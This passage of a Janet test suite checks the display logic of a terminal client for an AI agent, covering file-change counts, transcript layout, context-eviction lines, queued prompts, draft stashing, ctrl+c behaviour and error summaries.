  (check (deep= [4 2 2] [(a :added) (a :removed) (a :turns)]) "summed over its calls, two turns")
  (check (deep= @[[2 1 1] [1 3 1]] (map |[($ :turn) ($ :added) ($ :removed)] (a :calls))) "its calls newest first, by turn")
  (check (deep= (map |[($ :path) ($ :added)] entries) (map |[($ :path) ($ :added)] (lay/changes-ledger st)))
         "a second fold counts nothing twice")
  # A result landing again on the same call recounts it in place.
  (ig/apply-event st (ev "turn.tool_result" {"call-id" "c2" "tool-name" "eval" "result" "ok" "metadata" (diff-meta ["c.txt" 5 0])} "t2"))
  (def again (lay/changes-ledger st))
  (check (deep= @["c.txt" "a.txt" "b.txt"] (map |($ :path) again)) (string/format "%j" (map |($ :path) again)))
  (check (deep= [3 1 1] [((again 1) :added) ((again 1) :removed) ((again 1) :turns)]) "the call's old share came out")
  # A bounded diff's unlisted files are summed, a recount taking its share back.
  (check (zero? (get-in st [:changes-ledger :unlisted])) "nothing unlisted yet")
  (ig/apply-event st (ev "turn.tool_result" {"call-id" "c2" "tool-name" "eval" "result" "ok"
                                              "metadata" {"workspace_diff" {"files" [{"path" "c.txt" "added" 5 "removed" 0}] "truncated" 9}}} "t2"))
  (lay/changes-ledger st)
  (check (= 9 (get-in st [:changes-ledger :unlisted])) "the cut files counted")
  (ig/apply-event st (ev "turn.tool_result" {"call-id" "c2" "tool-name" "eval" "result" "ok"
                                              "metadata" {"workspace_diff" {"files" [{"path" "c.txt" "added" 5 "removed" 0}] "truncated" 3}}} "t2"))
  (lay/changes-ledger st)
  (check (= 3 (get-in st [:changes-ledger :unlisted])) "a recount replaces the call's share"))

(deftest "layout: a backgrounded call's changes outlive its exit fact"
  (def st (ig/make-state))
  (ig/apply-event st (ev "turn.input_committed" {"content" "go" "disposition" "started" "role" "user"} "t1"))
  (ig/apply-event st (ev "turn.tool_call_started" {"call-id" "c1" "tool-name" "eval" "arguments" "{}"} "t1"))
  (ig/apply-event st (ev "turn.tool_result" {"call-id" "c1" "tool-name" "eval" "result" "yielded"
                                              "metadata" (merge (diff-meta ["a.txt" 3 1]) {"background_shell" {"status" "running"}})} "t1"))
  (def row (find |(= :tool-call ($ :kind)) (ig/transcript-rows st)))
  (check (deep= @[["a.txt" 3]] (map |[($ :path) ($ :added)] (lay/changes-ledger st))) "the handoff's diff is counted")
  # The exit fact names no diff when the tree stood still after the yield.
  (ig/apply-event st (ev "turn.tool_result" {"call-id" "c1" "tool-name" "eval" "result" ""
                                              "metadata" {"background_shell" {"status" "exited" "exit_code" 0}}} "t1"))
  (check (deep= @[["a.txt" 3]] (map |[($ :path) ($ :added)] (lay/changes-ledger st))) "the ledger keeps the call's change")
  (check (deep= @["  ▸ a.txt +3 -1"] (map |($ :text) (lay/diff-file-llines row))) "and so do its sub-rows")
  # An exit fact with its own diff -- cumulative from the baseline -- replaces it.
  (ig/apply-event st (ev "turn.tool_result" {"call-id" "c1" "tool-name" "eval" "result" ""
                                              "metadata" (merge (diff-meta ["a.txt" 5 2]) {"background_shell" {"status" "exited"}})} "t1"))
  (check (deep= @[["a.txt" 5]] (map |[($ :path) ($ :added)] (lay/changes-ledger st))) "a later diff recounts the call"))

(deftest "layout: a changed file's long path loses its middle, never its counts"
  (def path "src/very/deep/tree/of/folders/that/goes/on/and/on/the-file.janet")
  (def row (ig/make-row {:kind :tool-call :tool-name "eval" :metadata (diff-meta [path 3 1])}))
  (def [line] (lay/diff-file-llines row 40))
  (def [_ plains] (lay/llines-rows [line] 40))
  (check (= 1 (length plains)) (string/format "%j" plains))
  (check (string/has-suffix? "the-file.janet +3 -1" (string/trim (first plains))) (first plains))
  (check (string/find "…/" (first plains)) "the cut is marked")
  (check (= "+3" (string/slice (line :text) ((first (line :spans)) :start) ((first (line :spans)) :end))) "the spans follow the cut")
  (def st (ig/make-state))
  (ig/apply-event st (ev "turn.input_committed" {"content" "edit" "disposition" "started" "role" "user"}))
  (ig/apply-event st (ev "turn.started" {}))
  (ig/apply-event st (ev "turn.tool_call_started" {"call-id" "c1" "tool-name" "eval" "arguments" "{}"}))
  (ig/apply-event st (ev "turn.tool_result" {"call-id" "c1" "tool-name" "eval" "result" "ok" "metadata" (diff-meta [path 3 1])}))
  (ig/apply-event st (ev "turn.completed" {}))
  (put lay/scope :detail :standard)
  (def [_ card] (lay/transcript-line-table (lay/project-state st :width 40)))
  (def at (find-index |(string/find "the-file.janet" $) card))
  (check (and at (string/find "▸ …/" (card at)) (string/find "+3 -1" (card at))) (string/format "%j" card))
  (check (string/find "↓ 1 line" (card (dec at))) "the call's own counts stay on its row"))

(deftest "layout: the tool output window collapses to five rows"
  (put lay/scope :detail :developer)
  (def row (ig/make-row {:kind :tool-call :tool-name "sh" :tool-args "{\"command\":\"seq 10\"}" :tool-status "completed"
                         :tool-call-id "c9" :text (string/join (map string (range 1 11)) "\n")}))
  (def [_ plains] (lay/llines-rows (lay/tool-output-llines row 60) 60))
  (check (= 5 (length plains)) "two head rows, the omission, two tail rows")
  (check (string/find "+6 lines (click to expand)" (plains 2)))
  (put lay/scope :expanded (lay/tool-row-expand-key row))
  (def [_ open] (lay/llines-rows (lay/tool-output-llines row 60) 60))
  (check (= 10 (length open)) "an expanded card shows every line")
  (put lay/scope :expanded nil)
  (put lay/scope :detail :standard))

(deftest "layout: an unbanded heading paints (### and a thought's #)"
  (def [_ plains] (lay/llines-rows (md/markdown-llines "### three\n#### four") 40))
  (check (deep= @["   three" "   four"] (map string/trimr plains)) "h3 and h4 stand in the prose gutter")
  (def [_ thought] (lay/llines-rows (md/markdown-llines "# one" :shadow true) 40))
  (check (= "   one" (string/trimr (first thought))) "a thought's heading is not banded"))

(deftest "layout: a context eviction's divider and counts line paint"
  (def st (ig/make-state))
  (def ev (fn [type payload] {"type" type "metadata" {"turn_id" "t1" "occurred_at" "2026-01-01T10:00:00.000Z"} "payload" payload}))
  (ig/apply-event st (ev "turn.input_committed" {"content" "hi" "disposition" "started" "role" "user"}))
  (ig/apply-event st (ev "turn.completed" {}))
  (ig/apply-event st {"type" "context.evicted" "metadata" {"occurred_at" "2026-01-01T10:00:01.000Z"} "payload" {"turns" ["t1"]}})
  (def [lines plains] (lay/transcript-line-table (lay/project-state st :width 80)))
  (check (find |(string/find "◆ Context retained from here" $) plains) "the seam divider")
  (check (find |(string/find "◆ Context evicted · 1 turn" $) plains) "an older fact's counts line")
  (check (= (length lines) (length plains)))
  # A fact from a branch the head left names turns this chain never held: nothing paints.
  (def gone (ig/make-state))
  (ig/apply-event gone (ev "turn.input_committed" {"content" "hi" "disposition" "started" "role" "user"}))
  (ig/apply-event gone (ev "turn.completed" {}))
  (ig/apply-event gone {"type" "context.evicted" "metadata" {"occurred_at" "2026-01-01T10:00:01.000Z"} "payload" {"turns" ["t-off"]}})
  (def [_ off] (lay/transcript-line-table (lay/project-state gone :width 80)))
  (check (not (find |(string/find "◆ Context" $) off)) (string/join off "\n"))
  # And an empty chain (all undone) shows no eviction at all.
  (def none (ig/make-state))
  (ig/apply-event none {"type" "context.evicted" "metadata" {"occurred_at" "2026-01-01T10:00:01.000Z"} "payload" {"turns" ["t1"]}})
  (def [_ empty] (lay/transcript-line-table (lay/project-state none :width 80)))
  (check (not (find |(string/find "◆ Context" $) empty)) "no divider over nothing"))

(deftest "layout: an eviction's summary says what went, how much and why"
  (check (= "◆ Context evicted · 3 turns · ~12.4k tokens · auto"
            (ig/eviction-summary-text {"turns" ["a" "b" "c"] "evicted-tokens" 12400 "reason" "budget_fill"
                                       "evicted-start-sequence" 12 "evicted-end-sequence" 40}))
         "prime's collapsed summary: count, tokens, reason, the span recall reads")
  (check (= "◆ Context evicted · 1 turn · /evict"
            (ig/eviction-summary-text {"turns" ["a"] "reason" "operator_requested"
                                       "evicted-start-sequence" 7 "evicted-end-sequence" 7}))
         "a one-fact span, no token count")
  (def st (ig/make-state))
  (def ev (fn [type payload] {"type" type "metadata" {"turn_id" "t1" "occurred_at" "2026-01-01T10:00:00.000Z"} "payload" payload}))
  (ig/apply-event st (ev "turn.input_committed" {"content" "hi" "disposition" "started" "role" "user"}))
  (ig/apply-event st (ev "turn.completed" {}))
  (ig/apply-event st {"type" "session.context.evicted" "metadata" {"occurred_at" "2026-01-01T10:00:01.000Z"}
                      "payload" {"turns" ["t1"] "evicted-tokens" 900 "reason" "provider_rejected"
                                 "evicted-start-sequence" 1 "evicted-end-sequence" 4}})
  (def [lines plains] (lay/transcript-line-table (lay/project-state st :width 100)))
  (def i (find-index |(string/find "◆ Context evicted" $) plains))
  (check (string/find "◆ Context evicted · 1 turn · ~900 tokens · provider rejected" (plains i))
         "the fact's own summary paints")
  (check (= (length lines) (length plains))))

(deftest "layout: a transcript line is an element, painted and plain from one tree"
  (def l (lay/lline :text "hello there" :role :prose :fill :user-block :aside (lay/seg :text "9:41 AM" :tone :muted)))
  (def [painted plains facts] (lay/lline-rows l 60))
  (check (deep= [painted plains facts] (lay/element-rows (panel/panel {} (lay/line-node l 60)) 60))
         "a panel of its element gives the line's rows, their plain twin and its facts")
  (check (and (string/has-suffix? "9:41 AM" (first plains)) (= 59 (length (first plains)))) "the aside stands flush right, the right padding past it")
  (check (= "9:41 AM" ((first facts) :aside)) "and the copy lane knows it")
  (def rule (lay/lline :text "" :rule true :tone :markdown-line))
  (check (= 1 (length (first (lay/lline-rows rule 30)))) "a rule is one row"))

(deftest "frame: exactly the window's rows, each the window's width"
  (def model (m/make-model :session-id "s-1"))
  (put model :target @{"provider" "mock" "model" "m1" "effort" "off"})
  (each profile [:none :ansi256 :truecolor]
    (theme/set-color-profile! profile)
    (each [w h] [[80 24] [100 30] [60 11] [48 12]]
      (frame/update model (msg/window-size w h))
      (def rows (frame/compose-frame model))
      (check (= h (length rows)) (string "rows at " w "x" h " " profile))
      (check (all |(= w (theme/text-display-width (mouse/plain-frame-row $))) rows)
             (string "widths at " w "x" h " " profile))))
  # A conversation's rows under a canvas the terminal has not named (no
  # ground of its own): a prompt's fill row pads by its painted width.
  (def st (model :state))
  (ig/apply-event st {"type" "turn.input_committed" "metadata" {"turn_id" "t1" "occurred_at" "2026-01-01T10:00:00.000Z"}
                      "payload" {"content" [{"type" "text" "text" "hi"}] "disposition" "started" "role" "user"}})
  (ig/apply-event st {"type" "turn.assistant_message_completed" "metadata" {"turn_id" "t1" "occurred_at" "2026-01-01T10:00:01.000Z"}
                      "payload" {"message" {"content" "Hello **world**"}}})
  (def ground (theme/palette :background))
  (put theme/palette :background @{})
  (theme/set-color-profile! :ansi256)
  (frame/update model (msg/window-size 100 30))
  (frame/render-state model)
  (def rows (frame/compose-frame model))
  (check (all |(= 100 (theme/text-display-width (mouse/plain-frame-row $))) rows)
         "a prompt's fill rows keep the window's width on the terminal's own ground")
  (put theme/palette :background ground)
  (theme/set-color-profile! :none))

(deftest "frame: a prompt sent to join the running turn shows until a round takes it"
  (def model (m/make-model :session-id "s-1"))
  (put model :target @{"provider" "mock" "model" "m1" "effort" "off"})
  (frame/update model (msg/window-size 80 24))
  (defn frame-of [payload] @{:type :gateway-frame :frame {"payload" payload}})
  (defn screen [] (frame/update model (msg/tick)) (string/join (map mouse/plain-frame-row (frame/compose-frame model)) "\n"))
  (frame/update model (frame-of {"type" "session_stream_event" "frame" {"event" (ev "turn.input_committed" {"content" "hi" "disposition" "started" "role" "user"})}}))
  (frame/update model (frame-of {"type" "session_stream_event" "frame" {"event" (ev "turn.started" {"model" "m1" "provider" "mock"})}}))
  (each c "and bye" (frame/update model (msg/key (string/from-bytes c) :text (string/from-bytes c))))
  (frame/update model (msg/key :enter))
  (check (string/find "joins the turn: and bye" (screen)) "the band says it joins")
  (check (string/find "0 queued prompts" (screen)) "it is not counted as queued")
  (def row (find |(= :pending-input ($ :kind)) ((model :state) :tail-rows)))
  (frame/update model (frame-of {"type" "session_stream_event" "frame"
                                 {"event" {"type" "turn.input_committed" "payload" {"content" "and bye" "disposition" "steered" "role" "user"}
                                           "metadata" {"turn_id" "t1" "command_id" (row :prompt-id) "occurred_at" "2026-01-01T10:00:01.000Z"}}}}))
  (check (not (string/find "joins the turn" (screen))) "taken: the band goes")
  (check (string/find "and bye" (screen)) "and the prompt is in the transcript")
  (each c "late" (frame/update model (msg/key (string/from-bytes c) :text (string/from-bytes c))))
  (frame/update model (msg/key :enter))
  (frame/update model (frame-of {"type" "session_stream_event" "frame" {"event" (ev "turn.completed" {"rounds" 1})}}))
  (check (not (string/find "joins the turn" (screen))) "one the turn never took goes when it ends")
  (each c "again" (frame/update model (msg/key (string/from-bytes c) :text (string/from-bytes c))))
  (put model :turn-in-flight "t2")
  (frame/update model (msg/key :enter))
  (def again (find |(= :pending-input ($ :kind)) ((model :state) :tail-rows)))
  (frame/update model (frame-of {"type" "gateway_turn_command_result"
                                 "result" {"status" "rejected" "command" "steer_turn" "command_id" (again :prompt-id) "message" "no turn is running"}}))
  (check (not (find |(= :pending-input ($ :kind)) ((model :state) :tail-rows))) "a refused one goes")
  # `late', given back as its turn ended, stood before it.
  (check (= "lateagain" (editor/value (model :editor))) (string "back to the composer, where it can be sent again: " (editor/value (model :editor))))
  (editor/reset (model :editor))
  (each c "next one" (frame/update model (msg/key (string/from-bytes c) :text (string/from-bytes c))))
  (frame/update model (msg/key :tab))
  (check (string/find "queued: next one" (screen)) "Tab queues it, shown under the bar")
  (check (string/find "1 queued prompt" (screen)) "and counted")
  (def queued (find |(= :pending-input ($ :kind)) ((model :state) :tail-rows)))
  (frame/update model (frame-of {"type" "session_stream_event" "frame"
                                 {"event" (ev "turn.input_committed" {"content" "next one" "disposition" "started" "role" "user"
                                                                      "prompt-id" (queued :prompt-id)} "t3")}}))
  (check (not (string/find "queued: next one" (screen))) "its turn starting takes it off"))

(deftest "a retried turn's line says the time it waited, not the wait planned, and keeps who said what"
  (defn at [type seconds payload]
    {"type" type "payload" payload
     "metadata" {"turn_id" "t1" "occurred_at" (string/format "2026-01-01T10:00:%06.3fZ" seconds)}})
  (defn ended [retries end &opt how]
    (def state (ig/make-state))
    (ig/apply-event state (at "turn.started" 0 {}))
    (each [when-at delay detail] retries
      (ig/apply-event state (at "turn.provider_retry" when-at {"delay-seconds" delay "status" 429 "provider" "mock" "detail" (or detail "slow down")})))
    (ig/apply-event state (at (or how "turn.cancelled") end {}))
    (find |($ :retry-tally) (ig/transcript-rows state)))
  (check (= "• Waited 0.6s to retry · mock 429: slow down" ((ended [[0.1 25]] 0.7) :text)) "stopped in its first wait: no retry was sent")
  (check (= "• Waited 4.0s through 2 retries · mock 429: slow down" ((ended [[0 1] [1 2] [3.1 4]] 4.1) :text)) "the last wait only as far as it went")
  (check (= "• Waited 3.0s through 2 retries · mock 429: slow down" ((ended [[0 1] [1 2]] 9 "turn.completed") :text)) "waits that passed count whole")
  (def long (ended [[0 1] [1 2]] 9 "turn.completed"))
  (put long :text (string "• Waited 3.0s through 2 retries · mock 429: " (string/repeat "too many words " 20)))
  (each w [50 90 160]
    (def plains ((lay/llines-rows (lay/row-llines long w) w) 1))
    (check (and (= 1 (length plains)) (string/find "mock 429" (first plains)) (string/find "…" (first plains)))
           (string/format "at %d the provider stays, the reason cut: %q" w plains))))

(deftest "frame: scrolled up while a turn runs, its live bar stays pinned"
  (def model (m/make-model :session-id "s-1"))
  (put model :target @{"provider" "mock" "model" "m1" "effort" "off"})
  (frame/update model (msg/window-size 80 24))
  (defn frame-of [payload] @{:type :gateway-frame :frame {"payload" payload}})
  (frame/update model (frame-of {"type" "session_stream_event" "frame" {"event" (ev "turn.input_committed" {"content" "hi" "disposition" "started" "role" "user"})}}))
  (frame/update model (frame-of {"type" "session_stream_event" "frame" {"event" (ev "turn.started" {"model" "m1" "provider" "mock"})}}))
  (frame/update model (frame-of {"type" "item_delta" "turn_id" "t1"
                                 "delta" {"type" "text" "text" (string/join (seq [i :range [0 60]] (string "line " i)) "\n\n")}}))
  (frame/update model (msg/tick))
  (defn rows [] (map mouse/plain-frame-row (frame/compose-frame model)))
  (check (some |(string/find "streaming" $) (rows)) "at the bottom, the bar ends the transcript")
  (frame/update model (msg/key :page-up))
  (check (not (m/band-window-at-bottom? (model :band))) "scrolled up")
  (def shown (rows))
  (check (some |(string/find "streaming" $) shown) (string "the bar is pinned:\n" (string/join shown "\n")))
  (frame/update model (frame-of {"type" "session_stream_event" "frame" {"event" (ev "turn.completed" {"rounds" 1})}}))
  (check (not (some |(string/find "streaming" $) (rows))) "the turn over, no bar"))

(deftest "frame: gateway frames fold, typing lands in the composer, keys route"
  (def model (m/make-model :session-id "s-1"))
  (put model :target @{"provider" "mock" "model" "m1" "effort" "off"})
  (frame/update model (msg/window-size 80 24))
  (defn frame-of [payload] @{:type :gateway-frame :frame {"payload" payload}})
  (frame/update model (frame-of {"type" "session_stream_event" "frame" {"event" (ev "turn.input_committed" {"content" "hi" "disposition" "started" "role" "user"})}}))
  (frame/update model (frame-of {"type" "session_stream_event" "frame" {"event" (ev "turn.started" {"model" "m1" "provider" "mock"})}}))
  (check (model :turn-in-flight) "turn.started puts a turn in flight")
  (frame/update model (frame-of {"type" "item_delta" "turn_id" "t1" "delta" {"type" "text" "text" "Hel"}}))
  (frame/update model (msg/tick))
  (def text (string/join (map mouse/plain-frame-row (frame/compose-frame model)) "\n"))
  (check (string/find "Hel" text) "the streamed text shows")
  (check (string/find "streaming" text) "the live bar names the activity")
  (check (string/find "esc" text) "and the stop key")
  (frame/update model (frame-of {"type" "session_stream_event" "frame" {"event" (ev "turn.completed" {"rounds" 1})}}))
  (check (nil? (model :turn-in-flight)) "turn.completed settles it")
  (each c "yo" (frame/update model (msg/key (string/from-bytes c) :text (string/from-bytes c))))
  (check (= "yo" (editor/value (model :editor))) "typing lands in the composer")
  (frame/update model (msg/key "o" :mod msg/mod-ctrl))
  (check (= :developer (model :tool-detail)) "ctrl+o switches the viewport")
  (def [_ first-cmd] (frame/update model (msg/key "q" :mod msg/mod-ctrl)))
  (check (not (and (function? first-cmd) (msg/is? (first-cmd) :quit))) "over the draft, ctrl+q asks again")
  (def [_ cmd] (frame/update model (msg/key "q" :mod msg/mod-ctrl)))
  (check (and (function? cmd) (msg/is? (cmd) :quit)) "and a second press quits"))

(deftest "prompt stash: a draft stays with the session it was typed in"
  (def model (m/make-model :session-id "s-a"))
  (frame/update model (msg/window-size 80 24))
  (def ed (model :editor))
  (editor/insert ed "fix the lexer\nthen ")
  (composer/attach-composer-paste model (string/repeat "x\n" 40))
  (composer/stage-composer-image model "image/png" "AAAA")
  (editor/cursor-left ed)
  (def text (editor/value ed))
  (def at [(ed :row) (ed :col)])
  (check (string/find "[Paste #1]" text) "the long paste collapsed to a marker")
  (frame/switch-session model "s-b")
  (check (editor/empty-editor? ed) "the other session opens on an empty composer")
  (check (and (empty? (model :pastes)) (empty? (model :pending-images))) "with no attachments of the first's")
  (editor/insert ed "b's own")
  (frame/switch-session model "s-a")
  (check (= text (editor/value ed)) "switching back puts the draft back")
  (check (deep= at [(ed :row) (ed :col)]) "the caret where it was")
  (check (string/has-prefix? "x\nx\n" (composer/expand-composer-pastes model "[Paste #1]")) "its paste marker still expands")
  (check (= 1 (length (model :pending-images))) "its picture still staged")
  (check (= prompt-stash/restored-status (get-in model [:composer-status :text])) "the composer says the draft came back")
  (check (composer/composer-status-lines model 60) "shown under the draft")
  (frame/switch-session model "s-b")
  (check (= "b's own" (editor/value ed)) "each session keeps its own")
  (frame/switch-session model "s-b")
  (check (= "b's own" (editor/value ed)) "a reattach to the same session leaves the composer alone")
  (editor/reset ed)
  (frame/switch-session model "s-c")
  (check (editor/empty-editor? ed) "an empty composer stashes nothing")
  (frame/switch-session model "s-a")
  (frame/switch-session model "s-c")
  (frame/switch-session model "s-a")
  (check (= text (editor/value ed)) "a restored draft is stashed again on the next switch"))

(deftest "ctrl+c: clears the draft, stops the turn, twice quits"
  (var now 100)
  (exit-guard/set-clock! (fn [] now))
  (defn ctrl-c [model] ((frame/update model (msg/key "c" :mod msg/mod-ctrl)) 1))
  (defn quits? [cmd] (and (function? cmd) (msg/is? (cmd) :quit)))
  (def model (m/make-model :session-id "s-1"))
  (frame/update model (msg/window-size 80 24))
  (def ed (model :editor))
  (editor/insert ed "half a thought")
  (put model :turn-in-flight "t-1")
  (check (not (quits? (ctrl-c model))) "a draft never quits")
  (check (editor/empty-editor? ed) "ctrl+c clears the draft")
  (check (not (model :stopping)) "and leaves the running turn alone")
  (check (nil? (model :exit-armed-at)) "nor arms the guard")
  (frame/update model (msg/key :up))
  (check (= "half a thought" (editor/value ed)) "up brings the cleared draft back")
  (editor/reset ed)
  (def stop (ctrl-c model))
  (check (and (function? stop) (model :stopping)) "on an empty composer ctrl+c stops the turn")
  (check (= exit-guard/stop-hint (get-in model [:composer-status :text])) "and says the turn is stopping and a second press quits")
  (+= now 1)
  (check (quits? (ctrl-c model)) "a second press inside the window quits")
  (put model :turn-in-flight nil)
  (put model :exit-armed-at nil)
  (check (not (quits? (ctrl-c model))) "idle, the first press only arms")
  (check (= exit-guard/exit-hint (get-in model [:composer-status :text])) "and says only that a second press quits")
  (+= now 2)
  (check (not (exit-guard/armed? model)) "the window closes after 1.5s")
  (check (not (quits? (ctrl-c model))) "a late second press arms afresh")
  (+= now 0.5)
  (frame/update model (msg/key "x" :text "x"))
  (check (nil? (model :exit-armed-at)) "another key disarms")
  (check (not= exit-guard/exit-hint (get-in model [:composer-status :text])) "and takes the hint down")
  (editor/reset ed)
  (ctrl-c model)
  (+= now 0.2)
  (check (quits? (ctrl-c model)) "a quick pair quits")
  (editor/insert ed "marked")
  (editor/select ed [0 0] [0 6])
  (def copy (ctrl-c model))
  (check (and (function? copy) (= "marked" (editor/value ed))) "ctrl+c over a selection copies, the draft kept")
  (def km (model :keymap))
  (check (keys/keybind-matches? km :interrupt "c" msg/mod-ctrl) "ctrl+c is a keymap action")
  (check (not (keys/keybind-matches? km :interrupt "c" (bor msg/mod-ctrl msg/mod-shift))) "ctrl+shift+c is not")
  (check (keys/keybind-matches? km :copy-selection "c" (bor msg/mod-ctrl msg/mod-shift)) "it copies")
  (exit-guard/set-clock! nil))

(deftest "ctrl+c over an open dialog closes it as esc would, and only that"
  (var now 100)
  (exit-guard/set-clock! (fn [] now))
  (defn ctrl-c [model] ((frame/update model (msg/key "c" :mod msg/mod-ctrl)) 1))
  (defn quits? [cmd] (and (function? cmd) (msg/is? (cmd) :quit)))
  (def model (m/make-model :session-id "s-1"))
  (frame/update model (msg/window-size 80 24))
  (def ed (model :editor))
  (editor/insert ed "half a thought")
  (put model :turn-in-flight "t-1")
  (dialog/open-picker-dialog model "Pick" [(dialog/picker-row :label "One" :value 1)] nil)
  (check (not (quits? (ctrl-c model))) "no quit")
  (check (nil? (model :dialog)) "the picker closes")
  (check (= "half a thought" (editor/value ed)) "the draft stays")
  (check (not (model :stopping)) "the running turn runs on")
  (check (nil? (model :exit-armed-at)) "the guard is not armed")
  (check (not= exit-guard/exit-hint (get-in model [:composer-status :text])) "nor its hint said")
  # A docked pane (/btw's, /context's) closes the same way, its Esc's way back taken.
  (var back 0)
  (dialog/open-picker-dialog model "/btw" [(dialog/picker-row :label "Q: why")] nil
                             :kind :btw :searchable true :on-cancel (fn [model] (++ back)))
  (ctrl-c model)
  (check (nil? (model :dialog)) "the pane closes")
  (check (= 1 back) "through its on-cancel, as esc")
  (editor/reset ed)
  (put model :turn-in-flight nil)
  (dialog/open-picker-dialog model "Pick" [(dialog/picker-row :label "One" :value 1)] nil)
  (ctrl-c model)
  (check (nil? (model :exit-armed-at)) "on an empty composer too, nothing armed")
  (check (not (quits? (ctrl-c model))) "the next press arms, it does not quit")
  (check (model :exit-armed-at) "the guard armed by the press after")
  (exit-guard/set-clock! nil))

(deftest "a listed call: ✓ done, ✗ failed, • running, its words and its lines"
  (defn call [& kvs] (table :kind :tool-call :tool-name "eval" ;kvs))
  (defn parts [row] (lay/call-line-parts row))
  (put lay/scope :now-ms nil)
  (check (deep= ["✓" :context-tools "eval" "(+ 1 2)" "↑ 1 ↓ 2 lines" nil]
                (parts (call :tool-args "{\"code\":\"(+ 1 2)\"}" :tool-status "complete" :text "3\n4")))
         "done: the command's first line, the lines in and out; no clocks, no time")
  (check (= "0.4s" ((parts (call :tool-status "complete" :started-ms 1000 :ended-ms 1400)) 5)) "a sub-second call")
  (check (= "1m 05s" ((parts (call :tool-status "error" :started-ms 0 :ended-ms 65000)) 5)) "a long one")
  (check (nil? ((parts (call :tool-status "running" :started-ms 0 :ended-ms 900)) 5)) "none while it runs, with no clock")
  (check (= "✗" ((parts (call :tool-args "{\"code\":\"(error 1)\"}" :tool-status "error" :error-p true :text "boom")) 0))
         "failed")
  (def running (parts (call :tool-args "{\"code\":\"(a)\\n(b)\"}" :tool-status "running" :text "partial")))
  (check (and (= "•" (running 0)) (= "↑ 2 lines" (running 4))) "running: its output not counted yet")
  (check (nil? ((parts (call :tool-name "read" :tool-args "")) 4)) "no lines, no counts"))

(deftest "an error's one-line summary: what went wrong, how many lines it stands for"
  (check (deep= ["error: boom" 2]
                (format/error-summary "error: boom\n  in foo [src/x.janet] on line 3, column 1\n  in bar [src/y.janet] on line 9, column 2"))
         "a Janet trace: its `error:' line")
  (check (deep= ["model \"x\" not found" 1]
                (format/error-summary "HTTP 404 from provider\n{\"error\":{\"message\":\"model \\\"x\\\" not found\",\"type\":\"invalid\"}}"))
         "a provider's JSON body: its own sentence")
  (check (deep= ["ValueError: boom" 2]
                (format/error-summary "Traceback (most recent call last):\n  File \"x.py\", line 1, in <module>\nValueError: boom"))
         "a Python traceback: the line after its frames")
  (check (deep= ["X failed" 2] (format/error-summary "X failed\n\nRun /login to sign in\nthen retry"))
         "a message says its failure first, as prime reads it")
  (check (deep= ["make: *** [all] Error 1" 2] (format/error-summary "cc -c x.c\n\nx.c:1: oops\nmake: *** [all] Error 1\n" :tail true))
         "a tool's output (TAIL): the last line that says something, blanks not counted")
  (check (deep= ["one line,  as   it is" 0] (format/error-summary "one line,  as   it is\n"))
         "a one-line error untouched")
  (check (deep= ["red alert" 1] (format/error-summary "\e[31mred\e[0m \e]8;;http://x\e\\alert\e]8;;\e\\\r\n  in f"))
         "escapes, hyperlinks and a CRLF stripped")
  (check (deep= ["a b" 2] (format/error-summary "x\na \x01\t  b  \n  in f")) "control bytes gone, blanks collapsed")
  (def [long] (format/error-summary (string (string/repeat "é" 200) "\n  in f")))
  (check (and (<= 158 (length long) 160) (string/has-suffix? "…" long) (= 0xC3 (in long (- (length long) 5))))
         "cut within 160 bytes, on a codepoint")
  (check (= 23 (length ((format/error-summary (string (string/repeat "x" 60) "\n  in f") :cap 23) 0))) "CAP overrides"))

(deftest "a failed turn and a failed call: one line in Standard, every line in Developer"
  (def st (ig/make-state))
  (ig/apply-event st (ev "turn.input_committed" {"content" "hi" "disposition" "started" "role" "user"}))
  (ig/apply-event st (ev "turn.started" {"model" "m1" "provider" "mock"}))
  (ig/apply-event st (ev "turn.tool_call_started" {"call-id" "c1" "tool-name" "eval" "arguments" "{\"code\":\"(boom)\"}"}))
  (ig/apply-event st (ev "turn.tool_result" {"call-id" "c1" "tool-name" "eval" "failed" true
                                             "result" "error: unknown symbol boom\n  in thunk [eval] on line 1, column 1\n  in run [cell.janet] on line 4, column 2"}))
  (ig/apply-event st (ev "turn.failed" {"error" "provider error 500\n{\"error\":{\"message\":\"upstream overloaded\"}}\n  at fetch (net.js:1:2)"}))
  (put lay/scope :expanded nil)
  (defn plains [detail]
    (put lay/scope :detail detail)
    (map string/trim ((lay/transcript-line-table (lay/project-state st :width 80)) 1)))
  (def std (plains :standard))
  (check (find |(= $ "■ Error: turn failed: upstream overloaded · 2 more lines") std) (string/format "the failed turn in one line: %j" std))
  (check (not (find |(string/find "provider error 500" $) std)) "its other lines hidden")
  (check (find |(= $ "⎿ error: unknown symbol boom · 2 more lines") std) "the failed call's error under its line")
  (check (not (find |(string/find "in thunk" $) std)) "its trace hidden")
  (def dev (plains :developer))
  (check (find |(string/find "turn failed: provider error 500" $) dev) "Developer: the turn's whole error")
  (check (find |(string/find "upstream overloaded" $) dev) "every line of it")
  (check (find |(string/find "in thunk [eval]" $) dev) "and the call's trace")
  (check (not (find |(string/find "more lines" $) dev)) "no summary")
  (put lay/scope :detail :standard)
  (check (empty? (lay/call-error-llines (table :kind :tool-call :tool-status "complete" :text "x\ny"))) "a call that worked: none")
  (check (= "x · 1 more line" ((first (lay/call-error-llines (table :kind :tool-call :tool-status "error" :text "x\n  y"))) :text))
         "one hidden line")
  (def one (ig/make-row {:kind :system-notice :text "turn failed: bad key" :error-p true}))
  (check (deep= @["■ Error: turn failed: bad key"] (map string/trim ((lay/llines-rows (lay/row-llines one 60) 60) 1)))
         "a one-line failure as it was"))

(deftest "a several-line failure folds: its summary in Standard, ▾ over every line in Developer"
  (put lay/scope :expanded nil)
  (put lay/scope :folds (table/weak-keys 8))
  (defn shown [row] (map string/trim ((lay/llines-rows (lay/row-llines row 60) 60) 1)))
  (def notice (ig/make-row {:kind :system-notice :error-p true
                            :text "turn failed: provider error 500\n{\"error\":{\"message\":\"overloaded\"}}"}))
  (check (= notice (lay/fold-block notice)) "a several-line failure is a fold")
  (check (nil? (lay/fold-block (ig/make-row {:kind :system-notice :text "turn failed: bad key" :error-p true})))
         "a one-line one is not")
  (put lay/scope :detail :standard)
  (check (deep= @["■ Error: turn failed: overloaded · 1 more line"] (shown notice)) "Standard: folded to its summary")
  (put lay/scope :detail :developer)
  (def dev (shown notice))
  (check (= "■ Error: turn failed: overloaded ▾" (first dev)) (string/format "Developer: unfolded, ▾: %j" dev))
  (check (= "turn failed: provider error 500" (get dev 1)) "every line of it under its summary")
  (lay/toggle-fold (lay/scope :folds) notice)
